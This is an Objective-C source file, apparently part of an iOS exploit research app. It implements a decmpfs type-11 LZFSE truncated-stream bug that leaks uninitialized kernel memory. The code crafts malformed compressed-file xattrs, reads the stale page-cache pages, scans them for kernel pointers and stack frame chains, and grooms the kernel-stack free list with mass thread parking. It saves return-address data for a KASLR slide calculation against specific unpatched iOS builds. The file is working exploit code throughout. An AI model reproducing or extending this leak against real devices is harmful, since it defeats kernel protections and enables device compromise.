//
//  P201LzfseStalePage.m — P201: decmpfs type-11 LZFSE truncated-stream stale-page probe
//  + optional kernel-stack groom (clean-room re-implementation of published
//  mechanism facts; NO Terminus source or templates — GPL never enters this repo).
//
//  MECHANISM (technique facts):
//    A UF_COMPRESSED APFS file with an inline type-11 com.apple.decmpfs xattr
//    (16-byte header: u32 magic = 0x636d7066 -> LE memory bytes 'f','p','m','c',
//     u32 type = 11, u64 uncompressed_size, followed by the LZFSE bvxn stream)
//    decompresses into page-cache pages taken from the VM free list. If the
//    decoder under-produces and reports success/full size, pread copies the
//    untouched remainder of those free-list pages to userspace UNINITIALIZED.
//    Public support matrix: live on iOS 27.0-27.2.1, fixed in iOS 27.3 (24C65 =
//    expected fixed-class — this probe verifies that on-device with the right
//    magic rather than assuming), NOT a 26.x fix per that matrix => worth testing
//    on iPhone 12 (26.5 23F77) where a KASLR-pin leak would be fresh ground.
//
//  VERIFIED ON macOS 15.7.8 BEFORE WRITING (our own ctypes harness):
//    - magic 0x636d7066: setxattr=0, chflags(UF_COMPRESSED)=0, st_size becomes
//      65536 from a 0-byte data fork; magic 0x66706d63 (old P126B bug): st_size
//      stays 0, pread=0.
//    - cut=22 of a 64-byte bvxn stream for 698B plaintext: pread=65536, only 29
//      of 698 plaintext bytes produced, 58,245 nonzero stale bytes returned.
//    - type-1 verbatim inline (usize=payload bytes, attr_size=usize+16) engages
//      and returns exact payload (our ENGAGE CONTROL for 24C65 note 111).
//
//  STAGES:
//    E (always): ENGAGE CONTROL — valid type-1 verbatim marker xattr with the
//       corrected 0x636d7066 magic + chflags. Proves whether decmpfs engages
//       on this device at all (falsifies P126B v1-v3's bad-magic "gate closed").
//    A (always): type-11 LZFSE truncated bvxn probe (cuts 22 and 12), 32 reads
//       per shape with msync(MS_INVALIDATE). Scans returned bytes for nonzero
//       stale tail, kernel-band qwords (0xfffffe00../0xffffffe0..ee/0xfffffff..)
//       and frame-record chains (>=3 ascending 16B-aligned links in one page,
//       top byte 0xff). Saves best page (p201_best_page.bin) and frame-chain
//       saved-LR low32 words (p201_lr_lo32.txt) for the Mac offline slide vote
//       against the exact device kernelcache. Read-only w.r.t. the kernel
//       beyond reading our OWN file; hasKread stays NO.
//    B (ARM-GATED p201_arm.txt; kill switch p201_noarm.txt): bounded kernel-
//       stack free-list groom before each read burst — 4 rounds of 256
//       pthreads (16KB stacks) blocked together in read() on a shared pipe;
//       closing the write end wakes all with EOF so their kernel stacks free
//       in a burst; sleep across the ~5s stack_collect tick, then re-read the
//       type-11 file. Never jetsam-hogs RAM. One tap per force-quit.
//

#import "P201LzfseStalePage.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <compression.h>
#import <fcntl.h>
#import <pthread.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>

#define P201_BUILD     @"p201-lzfse-stalepage-v1-cleanroom"
#define P201_MAGIC     0x636d7066u   /* LE bytes 'fpmc' */
#define P201_TYPE11    11u
#define P201_TYPE1     1u
#define P201_SIZE      65536u
#define P201_PLAIN     698u

static int g_p201_lfd = -1;

static void p201_lwrite(NSString *s) {
    if (g_p201_lfd < 0 || !s) return;
    const char *c = s.UTF8String;
    if (c) { write(g_p201_lfd, c, strlen(c)); write(g_p201_lfd, "\n", 1); }
}

static int p201_kband(uint64_t q) {
    uint32_t hi = (uint32_t)(q >> 32);
    if (hi == 0xfffffe00u) return 1;
    if (hi >= 0xffffffe0u && hi <= 0xffffffeeu) return 2;
    if ((q >> 36) == 0xfffffffu) return 3;
    return 0;
}

/* Find the longest 16-byte-aligned frame-record chain in a 16 KiB page:
 * a saved x29 in a 0xffffffxx page points at the next frame record in the
 * SAME page, strictly after the current record and 16B aligned. Each link's
 * saved LR is the qword beside it. Returns best chain length in links; when
 * lrWords is non-nil, appends saved-LR low32 values from chains of >=3 links. */
static int p201_frame_chain(const uint8_t *page, NSMutableArray<NSNumber *> *lrWords) {
    const uint64_t *w = (const uint64_t *)(const void *)page;
    int best = 0;
    for (unsigned off = 0; off + 32u <= 16384u; off += 16u) {
        uint64_t fp = w[off / 8u];
        if ((fp >> 40) != 0xffffffULL) continue;
        uint64_t pgbase = fp & ~0x3fffULL;
        if (pgbase + 16384u <= pgbase) continue;
        uint64_t ptr = fp;   /* current frame record's own address candidate: off maps to ptr? use index walk */
        (void)ptr;
        unsigned curOff = off;
        int len = 0;
        NSMutableArray<NSNumber *> *tmp = lrWords ? [NSMutableArray array] : nil;
        while (len < 200) {
            uint64_t curFpAddr = pgbase + curOff;
            uint64_t next = w[curOff / 8u];
            uint64_t lr   = w[curOff / 8u + 1u];
            if ((next >> 40) != 0xffffffULL || (next & ~0x3fffULL) != pgbase) break;
            unsigned nextOff = (unsigned)(next & 0x3fffULL);
            if ((nextOff & 15u) != 0 || nextOff <= curOff || nextOff + 16u > 16384u || next == curFpAddr) break;
            len++;
            if (tmp) [tmp addObject:@((unsigned)(lr & 0xffffffffu))];
            curOff = nextOff;
        }
        if (len > best) best = len;
        if (len >= 3 && tmp) { for (NSNumber *n in tmp) [lrWords addObject:n]; }
        if (best >= 64) break;
    }
    return best;
}

/* Bounded stack-park groom: 256 threads each blocked in read() on one shared
 * pipe. Closing the pipe write end delivers EOF to every blocked reader at
 * once, so all kernel stacks release together. Join reaps before next round. */
static int g_p201_prfd = -1;
static volatile int g_p201_entered = 0;

static void *p201_park_fn(void *unused) {
    (void)unused;
    __sync_add_and_fetch(&g_p201_entered, 1);
    char c;
    /* Blocks in kernel read() on an empty pipe whose write end is still open.
     * Closing write end in main returns 0 (EOF) on all blocked readers at once. */
    ssize_t r = read(g_p201_prfd, &c, 1);
    (void)r;
    return NULL;
}

static int p201_stack_burst(int nThreads) {
    if (nThreads < 1) nThreads = 1;
    if (nThreads > 512) nThreads = 512;
    int p[2] = {-1, -1};
    if (pipe(p) != 0) return -1;
    g_p201_prfd = p[0];
    g_p201_entered = 0;

    pthread_t *tids = calloc((size_t)nThreads, sizeof(pthread_t));
    if (!tids) { close(p[0]); close(p[1]); return -2; }
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 64 * 1024);

    int made = 0;
    for (int i = 0; i < nThreads; i++) {
        if (pthread_create(&tids[i], &attr, p201_park_fn, NULL) == 0) made++;
        else break;
    }
    /* Wait (bounded 300ms) for all created threads to enter read(), plus a
     * short settle margin so they are inside the kernel syscall. */
    for (int i = 0; i < 300 && g_p201_entered < made; i++) usleep(1000);
    usleep(30 * 1000);
    pthread_attr_destroy(&attr);

    close(p[1]);        /* EOF wakes all kernel readers at once -> stacks free */
    for (int i = 0; i < made; i++) pthread_join(tids[i], NULL);
    free(tids);
    close(p[0]);
    g_p201_prfd = -1;
    return made;
}

typedef struct {
    long long bestGot;
    int bestPlainMatch;
    int bestNzTail;
    int bestKptrs;
    int bestChain;
    int totalKptrQwords;
    int totalChainPages;
    int readsReturnedFull;
    int readsPositive;
} P201Stats;

static void p201_read_burst(NSString *path, const uint8_t *plain, NSMutableString *log,
                            void (^L)(NSString *), P201Stats *st, NSString *label,
                            int nReads, uint8_t *bestPageBuf, NSMutableArray<NSNumber *> *allLR) {
    const char *cp = path.fileSystemRepresentation;
    int fd = open(cp, O_RDONLY);
    if (fd < 0) { L([NSString stringWithFormat:@"%@ open failed errno=%d", label, errno]); return; }
    void *map = mmap(NULL, P201_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) { L([NSString stringWithFormat:@"%@ mmap failed errno=%d", label, errno]); close(fd); return; }

    uint8_t *buf = malloc(P201_SIZE);
    if (!buf) { munmap(map, P201_SIZE); close(fd); return; }

    for (int r = 0; r < nReads; r++) {
        memset(buf, 0, P201_SIZE);
        msync(map, P201_SIZE, MS_INVALIDATE);
        ssize_t got = pread(fd, buf, P201_SIZE, 0);
        if (got > 0) st->readsPositive++;
        if (got == (ssize_t)P201_SIZE) st->readsReturnedFull++;
        int pmatch = 0;
        int limit = got > 0 ? (int)(got < P201_PLAIN ? got : P201_PLAIN) : 0;
        for (int i = 0; i < limit; i++) { if (buf[i] == plain[i]) pmatch++; else break; }
        /* pmatch here = contiguous prefix length */
        int nzTail = 0, kp = 0, chainPages = 0, bestCh = 0;
        if (got > (ssize_t)P201_PLAIN) {
            for (size_t i = P201_PLAIN; i < (size_t)got; i++) if (buf[i]) nzTail++;
        }
        size_t fullPages = got > 0 ? ((size_t)got / 16384u) : 0;
        for (size_t pg = 0; pg < fullPages; pg++) {
            const uint8_t *p = buf + pg * 16384u;
            for (unsigned w = 0; w < 2048u; w++) {
                uint64_t q; memcpy(&q, p + w * 8u, 8);
                if (p201_kband(q)) kp++;
            }
            int cl = p201_frame_chain(p, (allLR && r < 4) ? allLR : nil);
            if (cl >= 3) { chainPages++; if (cl > bestCh) bestCh = cl; }
        }
        st->totalKptrQwords += kp;
        st->totalChainPages += chainPages;
        if (bestCh > st->bestChain) st->bestChain = bestCh;
        if (nzTail > st->bestNzTail || (kp > st->bestKptrs)) {
            st->bestNzTail = nzTail > st->bestNzTail ? nzTail : st->bestNzTail;
            st->bestKptrs = kp > st->bestKptrs ? kp : st->bestKptrs;
            if (bestPageBuf && got > 0) memcpy(bestPageBuf, buf, (size_t)(got < (ssize_t)P201_SIZE ? got : (ssize_t)P201_SIZE));
        }
        st->bestGot = got > st->bestGot ? got : st->bestGot;
        st->bestPlainMatch = pmatch > st->bestPlainMatch ? pmatch : st->bestPlainMatch;

        if (r < 3 || kp > 0 || (got == 65536 && nzTail > 1024 && r < 6)) {
            L([NSString stringWithFormat:@"%@ r%d: pread=%zd prefixMatch=%d nzTail=%d kptrQwords=%d chainPages=%d bestChain=%d",
               label, r, got, pmatch, nzTail, kp, chainPages, bestCh]);
        }
    }
    free(buf);
    munmap(map, P201_SIZE);
    close(fd);
}

@implementation P201LzfseStalePage

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
    NSString *lp = [docs stringByAppendingPathComponent:@"p201_lzfse_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_p201_lfd = lfd;
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"]; p201_lwrite(s);
        if (g_p201_lfd >= 0) fcntl(g_p201_lfd, F_FULLFSYNC);
    };

    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSwitch = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_noarm.txt"]];
    BOOL armB = !killSwitch && [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p201_arm.txt"]];

    L([NSString stringWithFormat:@"=== p201 session %@ BUILD %@ ===", LabLocalMilitaryNow() ?: @"?", P201_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@  build %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?", [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?"]);
    L(@"P201: clean-room type-11 LZFSE bvxn truncated-stream stale-page probe (mechanism from Terminus's published leak technique; ZERO Terminus code — GPL stays out). Magic = 0x636d7066 (LE 'fpmc' — fixes P126B's byte-swapped magic). Public matrix: live 27.0-27.2.1, FIXED in 27.3 (so 24C65 expected fixed-class — verified here), NOT listed as a 26.x fix -> PRIME test target = iPhone 12 (26.5 23F77) where stale kernel-stack pages give a KASLR pin. hasKread stays NO (kread32 gate).");
    L([NSString stringWithFormat:@"[gate] kill switch p201_noarm.txt=%@  stage B (stack groom)=%@ (p201_arm.txt)",
       killSwitch ? @"PRESENT-ABORT-ALL" : @"absent", armB ? @"ARMED" : @"off"]);
    if (killSwitch) {
        L(@"p201_noarm.txt present — exiting per kill-switch law. hasKread=NO.");
        if (g_p201_lfd >= 0) { close(g_p201_lfd); g_p201_lfd = -1; }
        return log;
    }

    /* ---- E: ENGAGE CONTROL (type-1 verbatim, corrected magic) ---- */
    uint8_t *plain = malloc(P201_PLAIN);
    for (unsigned i = 0; i < P201_PLAIN; i++) plain[i] = (uint8_t)(0x80u + (i % 26u));

    NSString *engPath = [docs stringByAppendingPathComponent:@"p201_engage_t1.bin"];
    {
        const char *ep = engPath.fileSystemRepresentation;
        unlink(ep);
        int efd = open(ep, O_CREAT | O_TRUNC | O_RDWR, 0600);
        if (efd >= 0) close(efd);
        size_t elen = 16 + 1024;   /* inline xattr budget: <=3072 verified on macOS; >=3800 silently declines UF_COMPRESSED */
        uint8_t *ex = malloc(elen);
        uint32_t mg = P201_MAGIC, ty = P201_TYPE1; uint64_t us = 1024;
        memcpy(ex, &mg, 4); memcpy(ex + 4, &ty, 4); memcpy(ex + 8, &us, 8);
        for (int i = 0; i < 1024; i++) ex[16 + i] = (uint8_t)(0x5A ^ (i & 0xff));
        errno = 0; int sx = setxattr(ep, "com.apple.decmpfs", ex, elen, 0, XATTR_NOFOLLOW);
        int se = sx ? errno : 0;
        errno = 0; int cf = chflags(ep, UF_COMPRESSED);
        int ce = cf ? errno : 0;
        free(ex);
        struct stat st = {0}; stat(ep, &st);
        int rfd = open(ep, O_RDONLY); int oe = rfd < 0 ? errno : 0;
        uint8_t rb[1024]; ssize_t g = rfd >= 0 ? pread(rfd, rb, sizeof rb, 0) : -1;
        if (rfd >= 0) close(rfd);
        int exact = 0;
        if (g == 1024) {
            exact = 1;
            for (int i = 0; i < 1024; i++) if (rb[i] != (uint8_t)(0x5A ^ (i & 0xff))) { exact = 0; break; }
        }
        L([NSString stringWithFormat:@"[E] ENGAGE CONTROL (type-1 verbatim 1024B marker, magic 0x636d7066): setxattr=%d(errno %d) chflags=%d(errno %d) st_size=%lld open=%d(err %d) pread=%zd EXACT_XATTR_PAYLOAD=%@",
           sx, se, cf, ce, (long long)st.st_size, rfd, oe, g, exact ? @"YES — DECMPFS ENGAGED (P126B gate-closed verdict REFUTED: its magic AND its 0x8000 inline size both exceeded inline budget)" : @"no (plain/short/denied)"]);
        unlink(ep);
    }

    /* ---- Craft type-11 LZFSE streams ---- */
    uint8_t enc[1024];
    size_t slen = compression_encode_buffer(enc, sizeof enc, plain, P201_PLAIN, NULL, COMPRESSION_LZFSE);
    L([NSString stringWithFormat:@"[setup] LZFSE encode %uB -> %zuB, magic=%c%c%c%c", P201_PLAIN, slen,
       slen >= 4 ? enc[0] : '?', slen >= 4 ? enc[1] : '?', slen >= 4 ? enc[2] : '?', slen >= 4 ? enc[3] : '?']);
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    NSMutableArray<NSNumber *> *cutsUsed = [NSMutableArray array];
    if (slen >= 40 && memcmp(enc, "bvxn", 4) == 0) {
        int cuts[2] = {22, 12};
        for (int ci = 0; ci < 2; ci++) {
            int cut = cuts[ci];
            size_t useLen = slen - (size_t)cut;
            NSString *p = [docs stringByAppendingPathComponent:[NSString stringWithFormat:@"p201_lz_cut%d.bin", cut]];
            const char *cp = p.fileSystemRepresentation;
            unlink(cp);
            int f = open(cp, O_CREAT | O_TRUNC | O_RDWR, 0600);
            if (f >= 0) close(f);
            size_t xlen = 16 + useLen;
            uint8_t *xb = malloc(xlen);
            uint32_t mg = P201_MAGIC, ty = P201_TYPE11; uint64_t us = P201_SIZE;
            memcpy(xb, &mg, 4); memcpy(xb + 4, &ty, 4); memcpy(xb + 8, &us, 8);
            memcpy(xb + 16, enc, useLen);
            errno = 0; int sx = setxattr(cp, "com.apple.decmpfs", xb, xlen, 0, XATTR_NOFOLLOW);
            int se = sx ? errno : 0;
            errno = 0; int cf = chflags(cp, UF_COMPRESSED);
            int ce = cf ? errno : 0;
            free(xb);
            struct stat st = {0}; stat(cp, &st);
            L([NSString stringWithFormat:@"[setup] cut=%d stream=%zuB: setxattr=%d(err %d) chflags=%d(err %d) st_size=%lld",
               cut, useLen, sx, se, cf, ce, (long long)st.st_size]);
            if (st.st_size == (off_t)P201_SIZE) {
                [paths addObject:p]; [cutsUsed addObject:@(cut)];
            } else {
                L([NSString stringWithFormat:@"[setup] cut=%d NOT ENGAGED (st_size != 65536) — skipping reads on this file", cut]);
                unlink(cp);
            }
        }
    }

    uint8_t *bestPage = calloc(1, P201_SIZE);
    NSMutableArray<NSNumber *> *allLR = [NSMutableArray array];

    if (paths.count == 0) {
        L(@"[A] no engaged type-11 file (chflags/xattr blocked or fixed-class validation) — clean negative for unarmed route.");
    } else {
        for (NSUInteger pi = 0; pi < paths.count; pi++) {
            P201Stats st = {0};
            L([NSString stringWithFormat:@"[A] ungroomed type-11 burst (cut %d):", [cutsUsed[pi] intValue]]);
            p201_read_burst(paths[pi], plain, log, L, &st, @"[A-raw]", 32, bestPage, allLR);
            L([NSString stringWithFormat:@"[A] cut %d summary: fullReads=%d posReads=%d maxGot=%lld maxPrefix=%d maxNzTail=%d maxKptrQwordsInOneRead(last-best-basis)=%d bestChainLinks=%d totalChainPages=%d totalKptrQwords=%d",
               [cutsUsed[pi] intValue], st.readsReturnedFull, st.readsPositive, st.bestGot, st.bestPlainMatch,
               st.bestNzTail, st.bestKptrs, st.bestChain, st.totalChainPages, st.totalKptrQwords]);
            if (st.readsReturnedFull == 32 && st.bestNzTail < 64) {
                L([NSString stringWithFormat:@"[A] cut %d verdict: FIXED-CLASS SHAPE (full-size read but tail zero/initialized — no stale disclosure observed in 32 reads)", [cutsUsed[pi] intValue]]);
            }
        }
    }

    /* ---- B: ARM-GATED stack-park groom + immediate reclaim ---- */
    if (armB && paths.count > 0) {
        L(@"[B] ARMED stack-park groom (4 bursts x up to 256 threads, ~5.5s stack_collect tick spacing, bounded RSS — NO memory hog):");
        for (int round = 0; round < 4; round++) {
            __block P201Stats bst = {0};
            __block int burstMade = 0;
            burstMade = p201_stack_burst(256);
            sleep(5);  /* allow pageout stack_collect tick to hand excess stacks to the VM free list */
            P201Stats *sp = &bst;
            for (NSUInteger pi = 0; pi < paths.count; pi++) {
                p201_read_burst(paths[pi], plain, log, L, sp, [NSString stringWithFormat:@"[B-r%d-c%@]", round, cutsUsed[pi]], 32, bestPage, allLR);
            }
            L([NSString stringWithFormat:@"[B] round %d (parked=%d): maxGot=%lld maxNzTail=%d bestChain=%d totalChainPages=%d totalKptrQwords=%d",
               round, burstMade, bst.bestGot, bst.bestNzTail, bst.bestChain, bst.totalChainPages, bst.totalKptrQwords]);
        }
    } else if (!armB) {
        L(@"[B] off (unarmed — create Documents/p201_arm.txt via Armory to run the stack-park groom).");
    }

    /* Persist best page + LR low32 list for offline exact-kernelcache slide vote on Mac */
    NSString *bpPath = [docs stringByAppendingPathComponent:@"p201_best_page.bin"];
    [[NSData dataWithBytes:bestPage length:P201_SIZE] writeToFile:bpPath atomically:YES];
    if (allLR.count > 0) {
        /* dedup low32 words */
        NSMutableSet<NSNumber *> *seen = [NSMutableSet setWithArray:allLR];
        NSMutableString *txt = [NSMutableString string];
        for (NSNumber *n in seen) [txt appendFormat:@"%08x\n", n.unsignedIntValue];
        [txt writeToFile:[docs stringByAppendingPathComponent:@"p201_lr_lo32.txt"] atomically:YES encoding:NSUTF8StringEncoding error:nil];
        L([NSString stringWithFormat:@"[vote] saved p201_best_page.bin + p201_lr_lo32.txt (%lu unique saved-LR low32 words from frame chains — pull via AFC for Mac slide vote)", (unsigned long)seen.count]);
    } else {
        L(@"[vote] zero frame-chain pages with >=3 links in returned buffers (no stack pages surfaced)");
    }

    for (NSString *p in paths) unlink(p.fileSystemRepresentation);
    free(plain);
    free(bestPage);
    L(@"hasKread=NO (gate stays kread32(kbase)==0xfeedfacf). Reading our own file pages only; panic not expected by construction. Log: p201_lzfse_log.txt.");
    if (g_p201_lfd >= 0) { close(g_p201_lfd); g_p201_lfd = -1; }
    return log;
}

@end
